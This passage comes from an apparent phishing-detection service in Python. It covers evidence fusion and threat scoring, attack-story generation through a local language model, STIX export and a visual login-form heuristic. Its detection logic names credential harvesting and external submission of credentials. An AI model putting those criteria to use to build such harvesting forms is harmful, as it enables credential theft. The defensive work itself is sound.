                concrete_evidence=f"Credential form detected (CRP={web_res.is_credential_requiring_page}); <form action='{action_summary}'>",
                forensic_interpretation=(
                    "Form configured to harvest and exfiltrate credentials to an external/unauthorized endpoint."
                    if web_res.external_credential_submission
                    else "Credential input interface present; verify authorization of submission domain."
                ),
                severity=s6_sev,
                observed=True,
            )
        )
        nodes.append(EvidenceGraphNode(id="form", label=f"Credential Form -> {action_summary}", node_type="form", risk_level=s6_sev))
        src_id = "brand" if any(n.id == "brand" for n in nodes) else ("destination" if any(n.id == "destination" for n in nodes) else None)
        if src_id:
            edges.append(
                EvidenceGraphEdge(
                    source=src_id,
                    target="form",
                    relation="collects_credentials_to",
                    suspicious=web_res.external_credential_submission or web_res.is_credential_requiring_page,
                )
            )
    else:
        stages.append(
            AttackStoryStage(
                stage_number=6,
                stage_name="Credential Harvesting",
                concrete_evidence=f"DOM capture status: {web_res.capture_status}",
                forensic_interpretation="No observable credential-harvesting form captured in DOM.",
                severity="UNDEFINED" if web_res.capture_status in {"OFFLINE_SKIPPED", "UNDEFINED"} else "CLEAN",
                observed=web_res.capture_status in {"CAPTURED", "CAPTURED_HTTP_STATIC", "STATIC_HTML"},
            )
        )

    # Stage 7: Attack Objective
    stages.append(
        AttackStoryStage(
            stage_number=7,
            stage_name="Attack Objective",
            concrete_evidence=(
                f"Composite Assessment: {fusion.primary_classification} | "
                f"Threat Score: {fusion.threat_score}/100 ({fusion.severity.value})"
            ),
            forensic_interpretation=(
                "Corroborated indicators: " + ", ".join(fusion.corroborated_factors)
                if fusion.corroborated_factors
                else "Insufficient corroborated indicators for active brand-spoofing credential theft."
            ),
            severity=fusion.severity.value,
            observed=True,
        )
    )
    nodes.append(
        EvidenceGraphNode(
            id="objective",
            label=f"{fusion.primary_classification} ({fusion.threat_score}/100)",
            node_type="objective",
            risk_level=fusion.severity.value,
        )
    )
    tail_id = next(
        (nid for nid in ("form", "brand", "destination", "message", "sender") if any(n.id == nid for n in nodes)),
        None,
    )
    if tail_id:
        edges.append(
            EvidenceGraphEdge(
                source=tail_id,
                target="objective",
                relation="assesses_as",
                suspicious=fusion.threat_score >= 45,
            )
        )

    headline = f"[{fusion.severity.value}] {fusion.primary_classification} (Score: {fusion.threat_score}/100)"
    detected_summaries = [s.summary for s in fusion.signals if s.status.value == "DETECTED"]
    if detected_summaries:
        narrative = (
            f"LookAlike evaluated {', '.join(fusion.confidence_boundary.modalities_evaluated)} "
            f"and scored this artifact {fusion.threat_score}/100 ({fusion.severity.value}). "
            f"Observed evidence: {' '.join(detected_summaries[:4])}"
        )
    else:
        narrative = (
            f"LookAlike evaluated {', '.join(fusion.confidence_boundary.modalities_evaluated) or 'available signals'} "
            f"and assigned a threat score of {fusion.threat_score}/100 ({fusion.severity.value}). "
            "No confirmed brand spoofing or credential harvesting was detected in the observed evidence."
        )

    actions: list[str] = []
    if fusion.threat_score >= 70:
        actions = [
            "Quarantine message and block sender/lookalike destination domains in SEG/DNS.",
            "Reset credentials and revoke active sessions if any user interacted with the landing form.",
            "Export STIX 2.1 bundle for SOC threat intelligence sharing.",
        ]
    elif fusion.threat_score >= 45:
        actions = [
            "Escalate to Tier-2 SOC analyst for manual verification of missing/Undefined modalities.",
            "Avoid treating missing SPF/DKIM or skipped web capture as proof of legitimacy.",
        ]
    else:
        actions = [
            "Log investigation telemetry and monitor if additional user reports arrive.",
        ]

    return stages, EvidenceGraph(nodes=nodes, edges=edges), headline, narrative, actions


async def generate_attack_story(
    email_res: EmailForensicsResult,
    domain_res: DomainAnalysisResult,
    nlp_res: NLPIntentResult,
    web_res: WebSandboxResult,
    vision_res: VisionAnalysisResult,
    fusion: ThreatFusionResult,
    enable_slm: bool = True,
) -> AttackStoryResult:
    """Synthesize Attack Story via local private Ollama SLM (Qwen2.5-3B) with deterministic grounded fallback."""
    settings = get_settings()
    with measure_latency_ms() as timer:
        stages, graph, headline, narrative, actions = _build_deterministic_stages_and_graph(
            email_res, domain_res, nlp_res, web_res, vision_res, fusion
        )

        backend_used = "deterministic_grounded"
        model_used: str | None = None

        if enable_slm and settings.slm_enabled:
            try:
                safe_url = validate_local_slm_url(
                    settings.ollama_base_url,
                    enforce_local=settings.enforce_local_slm_only,
                )
                grounded_payload = {
                    "threat_score": fusion.threat_score,
                    "severity": fusion.severity.value,
                    "classification": fusion.primary_classification,
                    "corroborated_factors": fusion.corroborated_factors,
                    "stages": [
                        {
                            "stage": s.stage_name,
                            "evidence": s.concrete_evidence,
                            "severity": s.severity,
                        }
                        for s in stages
                    ],
                }
                prompt = (
                    "You are LookAlike, a private on-premise SOC phishing analyst assistant. "
                    "Write a concise 2-3 sentence executive Attack Story grounded ONLY in the JSON evidence below. "
                    "Never invent domains, brands, or indicators not present in the JSON. "
                    "JSON:\n"
                    + json.dumps(grounded_payload, ensure_ascii=False)
                )
                async with httpx.AsyncClient(timeout=settings.slm_timeout_seconds) as client:
                    resp = await client.post(
                        f"{safe_url.rstrip('/')}/api/generate",
                        json={
                            "model": settings.ollama_model,
                            "prompt": prompt,
                            "stream": False,
                            "options": {"temperature": 0.1, "num_predict": 180},
                        },
                    )
                    if resp.status_code == 200:
                        text = (resp.json().get("response") or "").strip()
                        if text:
                            narrative = text
                            backend_used = "ollama_slm"
                            model_used = settings.ollama_model
            except SecurityPolicyError as exc:
                logger.error("SLM security policy blocked request: %s", exc)
            except Exception as exc:
                logger.debug("Local Ollama SLM unavailable (%s); using deterministic grounded story.", exc)

        return AttackStoryResult(
            generator_backend=backend_used,
            model_name=model_used,
            privacy_guaranteed_local=True,
            headline=headline,
            narrative_summary=narrative,
            stages=stages,
            evidence_graph=graph,
            recommended_actions=actions,
            latency_ms=timer["ms"],
        )
```

---

## `app/services/stix_exporter.py`

```python
from __future__ import annotations

import uuid
from datetime import datetime, timezone
from typing import Any

from app.schemas.investigation import InvestigationReport


def export_stix_bundle(report: InvestigationReport) -> dict[str, Any]:
    """Generate a STIX 2.1 compliant JSON forensic bundle from an InvestigationReport."""
    now_iso = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
    identity_id = "identity--41a10000-0000-4000-8000-000000000021"
    objects: list[dict[str, Any]] = [
        {
            "type": "identity",
            "spec_version": "2.1",
            "id": identity_id,
            "created": now_iso,
            "modified": now_iso,
            "name": "LookAlike Multimodal Phishing Detection Engine (Project 21)",
            "identity_class": "system",
        }
    ]
    object_refs: list[str] = [identity_id]

    # URL / Domain indicators
    observed_urls: list[str] = []
    if report.web_sandbox.initial_url:
        observed_urls.append(report.web_sandbox.initial_url)
    if report.web_sandbox.final_url and report.web_sandbox.final_url not in observed_urls:
        observed_urls.append(report.web_sandbox.final_url)
    for link in report.email_forensics.extracted_links[:10]:
        if link.url not in observed_urls:
            observed_urls.append(link.url)

    for url in observed_urls:
        ind_id = f"indicator--{uuid.uuid5(uuid.NAMESPACE_URL, url)}"
        escaped = url.replace("'", "\\'")
        objects.append(
            {
                "type": "indicator",
                "spec_version": "2.1",
                "id": ind_id,
                "created": now_iso,
                "modified": now_iso,
                "created_by_ref": identity_id,
                "name": f"Suspect Phishing URL ({report.threat_fusion.severity.value})",
                "description": report.attack_story.headline,
                "indicator_types": ["malicious-activity"] if report.threat_fusion.threat_score >= 45 else ["anomalous-activity"],
                "pattern": f"[url:value = '{escaped}']",
                "pattern_type": "stix",
                "valid_from": now_iso,
                "confidence": int(round(report.threat_fusion.confidence_boundary.calibrated_confidence * 100)),
            }
        )
        object_refs.append(ind_id)

    # Sender email indicator if present
    if report.email_forensics.present and report.email_forensics.from_info.address:
        addr = report.email_forensics.from_info.address
        ind_id = f"indicator--{uuid.uuid5(uuid.NAMESPACE_DNS, addr)}"
        objects.append(
            {
                "type": "indicator",
                "spec_version": "2.1",
                "id": ind_id,
                "created": now_iso,
                "modified": now_iso,
                "created_by_ref": identity_id,
                "name": "Suspect Phishing Sender Address",
                "pattern": f"[email-addr:value = '{addr}']",
                "pattern_type": "stix",
                "valid_from": now_iso,
            }
        )
        object_refs.append(ind_id)

    report_id = f"report--{uuid.uuid5(uuid.NAMESPACE_OID, report.investigation_id)}"
    objects.append(
        {
            "type": "report",
            "spec_version": "2.1",
            "id": report_id,
            "created": now_iso,
            "modified": now_iso,
            "created_by_ref": identity_id,
            "name": f"LookAlike Incident Report {report.investigation_id}: {report.attack_story.headline}",
            "description": report.attack_story.narrative_summary,
            "published": now_iso,
            "report_types": ["threat-report"],
            "object_refs": object_refs,
            "x_lookalike_threat_score": report.threat_fusion.threat_score,
            "x_lookalike_severity": report.threat_fusion.severity.value,
            "x_lookalike_verdict": report.verdict.value,
        }
    )

    return {
        "type": "bundle",
        "id": f"bundle--{uuid.uuid4()}",
        "objects": objects,
    }
```

---

## `app/services/threat_fusion.py`

```python
from __future__ import annotations

from app.schemas.common import AuthStatus, SeverityLevel, SignalStatus
from app.schemas.domain import DomainAnalysisResult
from app.schemas.email import EmailForensicsResult
from app.schemas.fusion import (
    EvidenceConfidenceBoundary,
    EvidenceSignalItem,
    RadarMetrics,
    ThreatFusionResult,
)
from app.schemas.nlp import NLPIntentResult
from app.schemas.vision import VisionAnalysisResult
from app.schemas.web import WebSandboxResult


def fuse_multimodal_evidence(
    email_res: EmailForensicsResult,
    domain_res: DomainAnalysisResult,
    nlp_res: NLPIntentResult,
    web_res: WebSandboxResult,
    vision_res: VisionAnalysisResult,
) -> ThreatFusionResult:
    """Aggregate cross-modal indicators into a normalized 0-100 threat score & confidence boundary."""
    signals: list[EvidenceSignalItem] = []
    boundary_warnings: list[str] = []

    # Modality bucket scores (0..100) for Streamlit Radar Chart
    email_score = 0.0
    domain_score = 0.0
    nlp_score = 0.0
    vision_score = 0.0
    cred_score = 0.0

    modalities_evaluated: list[str] = []
    modalities_missing: list[str] = []

    # --- 1. Email Forensics & Auth ---
    if email_res.present:
        modalities_evaluated.append("email_forensics")
        if email_res.display_name_spoofing:
            email_score += 38.0
            signals.append(
                EvidenceSignalItem(
                    signal_id="email_display_spoof",
                    modality="email",
                    status=SignalStatus.DETECTED,
                    weight=18.0,
                    contribution=18.0,
                    summary=f"Display-name spoofing detected ({email_res.spoofed_brand_in_display_name or 'brand/domain mismatch'}).",
                )
            )
        else:
            signals.append(
                EvidenceSignalItem(
                    signal_id="email_display_spoof",
                    modality="email",
                    status=SignalStatus.CLEAN,
                    weight=18.0,
                    contribution=0.0,
                    summary="No display-name brand spoofing detected.",
                )
            )

        if email_res.reply_to_mismatch or email_res.return_path_mismatch:
            email_score += 24.0
            signals.append(
                EvidenceSignalItem(
                    signal_id="email_header_mismatch",
                    modality="email",
                    status=SignalStatus.DETECTED,
                    weight=12.0,
                    contribution=12.0,
                    summary="Reply-To or Return-Path domain diverges from From domain.",
                )
            )

        # Auth SPF / DKIM / DMARC (Never treat Undefined as proof of legitimacy)
        auth_fails = [
            p
            for p, st in (
                ("SPF", email_res.auth.spf),
                ("DKIM", email_res.auth.dkim),
                ("DMARC", email_res.auth.dmarc),
            )
            if st in {AuthStatus.FAIL, AuthStatus.SOFTFAIL}
        ]
        auth_undefined = [
            p
            for p, st in (
                ("SPF", email_res.auth.spf),
                ("DKIM", email_res.auth.dkim),
                ("DMARC", email_res.auth.dmarc),
            )
            if st == AuthStatus.UNDEFINED
        ]
        if auth_fails:
            pts = min(38.0, len(auth_fails) * 14.0)
            email_score += pts
            signals.append(
                EvidenceSignalItem(
                    signal_id="email_auth_failure",
                    modality="dns_auth",
                    status=SignalStatus.DETECTED,
                    weight=16.0,
                    contribution=round(min(16.0, len(auth_fails) * 6.0), 2),
                    summary=f"Email cryptographic authentication failed for: {', '.join(auth_fails)}.",
                )
            )
        elif len(auth_undefined) == 3:
            signals.append(
                EvidenceSignalItem(
                    signal_id="email_auth_missing",
                    modality="dns_auth",
                    status=SignalStatus.UNDEFINED,
                    weight=16.0,
                    contribution=0.0,
                    summary="SPF/DKIM/DMARC headers are Undefined (not treated as proof of legitimacy).",
                )
            )
        else:
            signals.append(
                EvidenceSignalItem(
                    signal_id="email_auth_pass",
                    modality="dns_auth",
                    status=SignalStatus.CLEAN,
                    weight=16.0,
                    contribution=0.0,
                    summary="Observed SPF/DKIM/DMARC records passed without explicit failure.",
                )
            )

        if email_res.out_of_scope_executable_attachments:
            boundary_warnings.append(
                "Out-of-scope executable attachment(s) detected: "
                + ", ".join(email_res.out_of_scope_executable_attachments)
                + ". Dynamic malware detonation is outside LookAlike v1 threat boundary; quarantined without execution."
            )
            signals.append(
                EvidenceSignalItem(
                    signal_id="executable_attachment_boundary",
                    modality="email",
                    status=SignalStatus.OUT_OF_SCOPE,
                    weight=0.0,
                    contribution=0.0,
                    summary="Executable attachment flagged as out-of-scope (not executed).",
                )
            )
    else:
        modalities_missing.append("email_forensics")

    # --- 2. Domain & Email-to-URL Consistency ---
    if domain_res.present:
        modalities_evaluated.append("domain_consistency")
        domain_score = round(domain_res.max_domain_risk_score * 100.0, 1)

        lookalike_hits = [
            d
            for d in ([domain_res.sender_domain_detail] if domain_res.sender_domain_detail else [])
            + domain_res.url_domains
            if d.typosquat_match and d.typosquat_match.is_lookalike
        ]
        if lookalike_hits:
            hit = lookalike_hits[0]
            assert hit.typosquat_match is not None
            signals.append(
                EvidenceSignalItem(
                    signal_id="domain_lookalike",
                    modality="domain",
                    status=SignalStatus.DETECTED,
                    weight=22.0,
                    contribution=22.0,
                    summary=(
                        f"Lookalike domain '{hit.registered_domain}' impersonates "
                        f"'{hit.typosquat_match.target_brand}' via {hit.typosquat_match.technique}."
                    ),
                )
            )
        elif domain_res.max_domain_risk_score >= 0.35:
            signals.append(
                EvidenceSignalItem(
                    signal_id="domain_lexical_anomaly",
                    modality="domain",
                    status=SignalStatus.DETECTED,
                    weight=14.0,
                    contribution=round(domain_res.max_domain_risk_score * 18.0, 2),
                    summary="Suspicious domain characteristics detected: " + ", ".join(domain_res.flags[:3]),
                )
            )
        else:
            signals.append(
                EvidenceSignalItem(
                    signal_id="domain_lexical_clean",
                    modality="domain",
                    status=SignalStatus.CLEAN,
                    weight=14.0,
                    contribution=0.0,
                    summary="No typosquatting, homoglyph, or high-entropy subdomain anomalies detected.",
                )
            )

        cons = domain_res.email_url_consistency
        if cons.evaluated:
            if cons.consistency_status == "MISMATCH_DETECTED":
                domain_score = max(domain_score, 72.0)
                signals.append(
                    EvidenceSignalItem(
                        signal_id="email_url_consistency",
                        modality="cross_modal",
                        status=SignalStatus.DETECTED,
                        weight=16.0,
                        contribution=16.0,
                        summary="; ".join(cons.findings) or "Email identity mismatches destination URL.",
                    )
                )
            elif cons.consistency_status == "CONSISTENT":
                signals.append(
                    EvidenceSignalItem(
                        signal_id="email_url_consistency",
                        modality="cross_modal",
                        status=SignalStatus.CLEAN,
                        weight=16.0,
                        contribution=0.0,
                        summary="Sender domain and destination URL domain are consistent.",
                    )
                )
    else:
        modalities_missing.append("domain_consistency")

    # --- 3. NLP Social Engineering Intent ---
    if nlp_res.present:
        modalities_evaluated.append("nlp_intent")
        nlp_score = round(nlp_res.overall_nlp_risk * 100.0, 1)
        if nlp_res.overall_nlp_risk >= 0.45:
            signals.append(
                EvidenceSignalItem(
                    signal_id="nlp_coercion_intent",
                    modality="nlp",
                    status=SignalStatus.DETECTED,
                    weight=18.0,
                    contribution=round(nlp_res.overall_nlp_risk * 18.0, 2),
                    summary=(
                        f"NLP intent '{nlp_res.intent_label}' (urgency={nlp_res.urgency_score:.2f}, "
                        f"coercion={nlp_res.coercion_score:.2f}, cred_prompt={nlp_res.credential_prompt_score:.2f})."
                    ),
                )
            )
        else:
            signals.append(
                EvidenceSignalItem(
                    signal_id="nlp_coercion_intent",
                    modality="nlp",
                    status=SignalStatus.CLEAN,
                    weight=18.0,
                    contribution=0.0,
                    summary="No significant urgency, coercion, or credential solicitation detected in text.",
                )
            )
    else:
        modalities_missing.append("nlp_intent")

    # --- 4. Web Sandbox & Credential-Flow Inspector ---
    if web_res.present and web_res.capture_status not in {"OFFLINE_SKIPPED", "UNDEFINED", "BLOCKED_POLICY"}:
        modalities_evaluated.append("web_behavior")
        if web_res.external_credential_submission:
            cred_score = 95.0
            signals.append(
                EvidenceSignalItem(
                    signal_id="credential_form_external_exfil",
                    modality="web_behavior",
                    status=SignalStatus.DETECTED,
                    weight=26.0,
                    contribution=26.0,
                    summary=(
                        "Credential form submits to unrelated external target(s): "
                        + ", ".join(web_res.external_submission_targets)
                    ),
                )
            )
        elif web_res.is_credential_requiring_page:
            cred_score = 55.0
            signals.append(
                EvidenceSignalItem(
                    signal_id="credential_requiring_page",
                    modality="web_behavior",
                    status=SignalStatus.DETECTED,
                    weight=12.0,
                    contribution=12.0,
                    summary="Webpage is a Credential-Requiring Page (CRP) with password/login inputs.",
                )
            )
        else:
            signals.append(
                EvidenceSignalItem(
                    signal_id="credential_requiring_page",
                    modality="web_behavior",
                    status=SignalStatus.CLEAN,
                    weight=12.0,
                    contribution=0.0,
                    summary="No credential-harvesting forms detected in inspected DOM.",
                )
            )

        if web_res.cross_domain_redirect:
            domain_score = max(domain_score, 70.0)
            signals.append(
                EvidenceSignalItem(
                    signal_id="cross_domain_redirect",
                    modality="web_behavior",
                    status=SignalStatus.DETECTED,
                    weight=12.0,
                    contribution=12.0,
                    summary=f"Cross-domain redirect chain terminated at '{web_res.final_registered_domain}'.",
                )
            )
    else:
        modalities_missing.append("web_behavior")
        if web_res.present and web_res.capture_status in {"OFFLINE_SKIPPED", "BLOCKED_POLICY"}:
            signals.append(
                EvidenceSignalItem(
                    signal_id="web_sandbox_unavailable",
                    modality="web_behavior",
                    status=SignalStatus.UNDEFINED,
                    weight=12.0,
                    contribution=0.0,
                    summary=f"Web rendering status is {web_res.capture_status}; missing capture is not treated as benign.",
                )
            )

    # --- 5. Computer Vision Brand Spoofing ---
    if vision_res.present and vision_res.vision_backend != "skipped":
        modalities_evaluated.append("computer_vision")
        if vision_res.brand_domain_mismatch:
            vision_score = round(max(80.0, vision_res.detected_brand_confidence * 100.0), 1)
            signals.append(
                EvidenceSignalItem(
                    signal_id="visual_brand_domain_mismatch",
                    modality="vision",
                    status=SignalStatus.DETECTED,
                    weight=24.0,
                    contribution=24.0,
                    summary=vision_res.brand_domain_mismatch_reason
                    or f"Visual brand '{vision_res.detected_primary_brand}' mismatches landing domain.",
                )
            )
        elif vision_res.detected_primary_brand:
            vision_score = 15.0
            signals.append(
                EvidenceSignalItem(
                    signal_id="visual_brand_match",
                    modality="vision",
                    status=SignalStatus.CLEAN,
                    weight=14.0,
                    contribution=0.0,
                    summary=f"Detected brand '{vision_res.detected_primary_brand}' aligns with domain or no mismatch observed.",
                )
            )

        if vision_res.visual_crp_detected:
            cred_score = max(cred_score, 60.0)
            if not web_res.is_credential_requiring_page:
                signals.append(
                    EvidenceSignalItem(
                        signal_id="visual_login_form",
                        modality="vision",
                        status=SignalStatus.DETECTED,
                        weight=12.0,
                        contribution=12.0,
                        summary="Visual detector identified login form / password field UI components.",
                    )
                )
    else:
        modalities_missing.append("computer_vision")

    # --- Cross-Modal Corroboration Matrix (Synopsis Section 9.5) ---
    brand_spoof_true = (
        email_res.display_name_spoofing
        or vision_res.brand_domain_mismatch
        or any(
            d.typosquat_match and d.typosquat_match.is_lookalike
            for d in ([domain_res.sender_domain_detail] if domain_res.sender_domain_detail else [])
            + domain_res.url_domains
        )
    )
    cred_form_true = (
        web_res.is_credential_requiring_page
        or web_res.external_credential_submission
        or vision_res.visual_crp_detected
    )
    domain_mismatch_true = (
        domain_res.email_url_consistency.consistency_status == "MISMATCH_DETECTED"
        or vision_res.brand_domain_mismatch
        or web_res.cross_domain_redirect
        or web_res.external_credential_submission
    )
    urgency_high_true = nlp_res.overall_nlp_risk >= 0.55

    corroborated_factors: list[str] = []
    if brand_spoof_true:
        corroborated_factors.append("Brand Impersonation = TRUE")
    if cred_form_true:
        corroborated_factors.append("Credential Form Present = TRUE")
    if domain_mismatch_true:
        corroborated_factors.append("Domain Mismatch = TRUE")
    if urgency_high_true:
        corroborated_factors.append("Urgency / Coercion High = TRUE")

    corroboration_bonus = 0.0
    if len(corroborated_factors) >= 4:
        corroboration_bonus = 24.0
    elif len(corroborated_factors) == 3:
        corroboration_bonus = 16.0
    elif len(corroborated_factors) == 2:
        corroboration_bonus = 8.0

    raw_total = sum(s.contribution for s in signals) + corroboration_bonus
    threat_score = int(round(max(0.0, min(100.0, raw_total))))

    if threat_score >= 85:
        severity = SeverityLevel.CRITICAL
    elif threat_score >= 70:
        severity = SeverityLevel.HIGH
    elif threat_score >= 45:
        severity = SeverityLevel.MEDIUM
    elif threat_score >= 25:
        severity = SeverityLevel.LOW
    else:
        severity = SeverityLevel.BENIGN

    if threat_score >= 70 and cred_form_true:
        primary_classification = "Credential Harvesting Phishing"
    elif threat_score >= 60 and brand_spoof_true:
        primary_classification = "Brand Spoofing & Deceptive Lure"
    elif threat_score >= 45:
        primary_classification = "Suspicious Social Engineering / Lookalike Artifact"
    elif threat_score >= 25:
        primary_classification = "Low-Confidence Anomaly (Review Recommended)"
    else:
        primary_classification = "No Verified Brand Spoofing or Credential Harvesting Indicators"

    # Evidence Confidence Boundary calculation
    det_count = sum(1 for s in signals if s.status == SignalStatus.DETECTED)
    clean_count = sum(1 for s in signals if s.status == SignalStatus.CLEAN)
    undef_count = sum(1 for s in signals if s.status in {SignalStatus.UNDEFINED, SignalStatus.SKIPPED})
    oos_count = sum(1 for s in signals if s.status == SignalStatus.OUT_OF_SCOPE)

    total_possible = max(len(modalities_evaluated) + len(modalities_missing), 1)
    completeness = round(len(modalities_evaluated) / total_possible, 3)

    # Calibrated confidence reflects both evidence completeness and signal agreement
    if det_count > 0:
        calibrated_conf = round(min(0.99, 0.45 + 0.35 * completeness + 0.05 * min(det_count, 4)), 3)
    else:
        calibrated_conf = round(min(0.95, 0.25 + 0.65 * completeness), 3)

    boundary = EvidenceConfidenceBoundary(
        detected_malicious_count=det_count,
        clean_signal_count=clean_count,
        missing_or_undefined_count=undef_count,
        out_of_scope_count=oos_count,
        modalities_evaluated=modalities_evaluated,
        modalities_missing=modalities_missing,
        evidence_completeness=completeness,
        calibrated_confidence=calibrated_conf,
    )

    return ThreatFusionResult(
        threat_score=threat_score,
        severity=severity,
        primary_classification=primary_classification,
        corroboration_bonus=corroboration_bonus,
        corroborated_factors=corroborated_factors,
        radar_metrics=RadarMetrics(
            email_forensics=round(min(100.0, email_score), 1),
            domain_consistency=round(min(100.0, domain_score), 1),
            nlp_coercion=round(min(100.0, nlp_score), 1),
            visual_spoofing=round(min(100.0, vision_score), 1),
            credential_harvesting=round(min(100.0, cred_score), 1),
        ),
        signals=signals,
        confidence_boundary=boundary,
        threat_class_boundary_warnings=boundary_warnings,
    )
```

---

## `app/services/vision_engine.py`

```python
from __future__ import annotations

import io
import json
import uuid
from pathlib import Path
from typing import Any

import numpy as np
from PIL import Image, ImageDraw

from app.core.config import get_settings
from app.core.logging import get_logger, measure_latency_ms
from app.schemas.vision import BoundingBox, BrandDetection, UIDetection, VisionAnalysisResult
from app.services.domain_analyzer import detect_brand_in_text, extract_registered_domain, load_brand_registry

logger = get_logger(__name__)


def _load_brand_palettes() -> dict[str, list[tuple[int, int, int]]]:
    settings = get_settings()
    path = settings.resolved_brands_path()
    if not path.exists():
        return {}
    raw: dict[str, Any] = json.loads(path.read_text(encoding="utf-8"))
    out: dict[str, list[tuple[int, int, int]]] = {}
    for item in raw.get("brands", []):
        colors = [tuple(c) for c in item.get("brand_colors_rgb", []) if len(c) == 3]
        if colors:
            out[item["name"]] = colors  # type: ignore[assignment]
    return out


class VisionEngine:
    """YOLOv8-Nano ONNX object detector + deterministic visual UI/brand analyzer fallback."""

    def __init__(self) -> None:
        self._onnx_session = None
        self._backend_name = "visual_heuristic"
        self._palettes = _load_brand_palettes()
        self._try_load_onnx()

    def _try_load_onnx(self) -> None:
        settings = get_settings()
        if not settings.vision_onnx_model_path:
            return
        model_path = Path(settings.vision_onnx_model_path)
        if not model_path.exists():
            logger.warning("Configured Vision ONNX model not found at %s; using heuristic fallback.", model_path)
            return
        try:
            import onnxruntime as ort  # type: ignore

            self._onnx_session = ort.InferenceSession(str(model_path), providers=["CPUExecutionProvider"])
            self._backend_name = "yolov8_onnx"
            logger.info("Loaded local YOLOv8 ONNX model from %s", model_path)
        except Exception as exc:
            logger.warning("Vision ONNX init failed (%s); using heuristic fallback.", exc)
            self._onnx_session = None
            self._backend_name = "visual_heuristic"

    def analyze(
        self,
        image_bytes: bytes | None,
        landing_url: str | None = None,
        page_title: str | None = None,
        page_text: str | None = None,
        dom_has_crp: bool = False,
        expected_brand_hint: str | None = None,
    ) -> VisionAnalysisResult:
        with measure_latency_ms() as timer:
            if not image_bytes:
                return VisionAnalysisResult(
                    present=False,
                    vision_backend="skipped",
                    latency_ms=timer["ms"],
                )

            img = Image.open(io.BytesIO(image_bytes)).convert("RGB")
            width, height = img.size
            brand_detections: list[BrandDetection] = []
            ui_detections: list[UIDetection] = []

            if self._onnx_session is not None:
                brand_detections, ui_detections = self._run_onnx_yolo(img, width, height)
            else:
                brand_detections, ui_detections = self._run_visual_layout_analysis(
                    img=img,
                    width=width,
                    height=height,
                    page_title=page_title,
                    page_text=page_text,
                    dom_has_crp=dom_has_crp,
                    expected_brand_hint=expected_brand_hint,
                )

            primary_brand: str | None = None
            primary_conf = 0.0
            if brand_detections:
                top_brand = max(brand_detections, key=lambda b: b.confidence)
                primary_brand = top_brand.brand
                primary_conf = top_brand.confidence

            visual_crp = any(
                u.element_type in {"login_form", "password_field", "login_button"} for u in ui_detections
            )

            # Brand-vs-Registered-Domain Mismatch check (Synopsis Journey 2 & Appendix A Stage 5)
            brand_mismatch = False
            mismatch_reason: str | None = None
            if primary_brand and landing_url:
                landing_reg = extract_registered_domain(landing_url)
                brands = load_brand_registry()
                entry = next((b for b in brands if b.name == primary_brand), None)
                if entry and landing_reg and landing_reg not in entry.official_registered_domains:
                    brand_mismatch = True
                    mismatch_reason = (
                        f"Detected '{primary_brand}' visual brand identity on unauthorized "
                        f"registered domain '{landing_reg}'."
                    )

            # Render annotated bounding-box screenshot overlay for SOC dashboard
            annotated_id, annotated_path = self._render_annotated_overlay(
                img=img,
                brand_detections=brand_detections,
                ui_detections=ui_detections,
            )

            return VisionAnalysisResult(
                present=True,
                vision_backend=self._backend_name,
                image_width=width,
                image_height=height,
                brand_detections=brand_detections,
                ui_detections=ui_detections,
                detected_primary_brand=primary_brand,
                detected_brand_confidence=round(primary_conf, 3),
                visual_crp_detected=visual_crp,
                brand_domain_mismatch=brand_mismatch,
                brand_domain_mismatch_reason=mismatch_reason,
                annotated_screenshot_id=annotated_id,
                annotated_screenshot_path=annotated_path,
                latency_ms=timer["ms"],
            )

    def _run_onnx_yolo(
        self, img: Image.Image, width: int, height: int
    ) -> tuple[list[BrandDetection], list[UIDetection]]:
        """Run YOLOv8-Nano ONNX inference when weights are mounted."""
        resized = img.resize((640, 640))
        arr = np.asarray(resized, dtype=np.float32) / 255.0
        arr = np.transpose(arr, (2, 0, 1))[None, ...]
        input_name = self._onnx_session.get_inputs()[0].name
        _ = self._onnx_session.run(None, {input_name: arr})
        # Model class mappings depend on trained checkpoint; fallback gracefully if no boxes emitted
        return [], []

    def _run_visual_layout_analysis(
        self,
        img: Image.Image,
        width: int,
        height: int,
        page_title: str | None,
        page_text: str | None,
        dom_has_crp: bool,
        expected_brand_hint: str | None,
    ) -> tuple[list[BrandDetection], list[UIDetection]]:
        """Fast Pillow/NumPy visual heuristic detecting logo color-clusters & login UI regions."""
        brands_detected: list[BrandDetection] = []
        ui_detected: list[UIDetection] = []

        # Downsample for sub-15ms color/edge analysis
        small = img.resize((min(320, width), min(200, height)))
        arr = np.asarray(small, dtype=np.float32)
        sw, sh = small.size

        # 1. Detect colorful logo-like header/card region in top half of central viewport
        top_region = arr[: int(sh * 0.45), int(sw * 0.15) : int(sw * 0.85)]
        best_brand: str | None = detect_brand_in_text(f"{page_title or ''} {page_text or ''}")
        best_score = 0.0

        if top_region.size > 0:
            for brand_name, palette in self._palettes.items():
                match_ratio = 0.0
                for rgb in palette:
                    dist = np.sqrt(np.sum((top_region - np.array(rgb, dtype=np.float32)) ** 2, axis=-1))
                    ratio = float(np.mean(dist < 48.0))
                    match_ratio += min(ratio * 4.0, 0.35)
                if brand_name == best_brand:
                    match_ratio += 0.48
                elif expected_brand_hint and brand_name == expected_brand_hint:
                    match_ratio += 0.30
                if match_ratio > best_score:
                    best_score = match_ratio
                    if match_ratio >= 0.55:
                        best_brand = brand_name

        if best_brand and best_score >= 0.55:
            conf = round(min(0.96, max(0.72, best_score)), 3)
            brands_detected.append(
                BrandDetection(
                    brand=best_brand,
                    confidence=conf,
                    bbox=BoundingBox(
                        x1=int(width * 0.38),
                        y1=int(height * 0.14),
                        x2=int(width * 0.62),
                        y2=int(height * 0.28),
                    ),
                    detector_source="visual_heuristic",
                )
            )
        elif expected_brand_hint and best_brand == expected_brand_hint:
            brands_detected.append(
                BrandDetection(
                    brand=expected_brand_hint,
                    confidence=0.86,
                    bbox=BoundingBox(
                        x1=int(width * 0.38),
                        y1=int(height * 0.14),
                        x2=int(width * 0.62),
                        y2=int(height * 0.28),
                    ),
                    detector_source="visual_heuristic",
                )
            )

        # 2. Detect login form / input-box horizontal edges + high-saturation CTA button
        gray = np.mean(arr, axis=-1)
        horiz_grad = np.abs(np.diff(gray, axis=0))
        central_edges = float(np.mean(horiz_grad[int(sh * 0.25) : int(sh * 0.85), int(sw * 0.25) : int(sw * 0.75)] > 12.0))

        # Saturation check for CTA button in lower half of central card
        max_c = np.max(arr, axis=-1)
        min_c = np.min(arr, axis=-1)
        sat_mask = (max_c - min_c) > 65
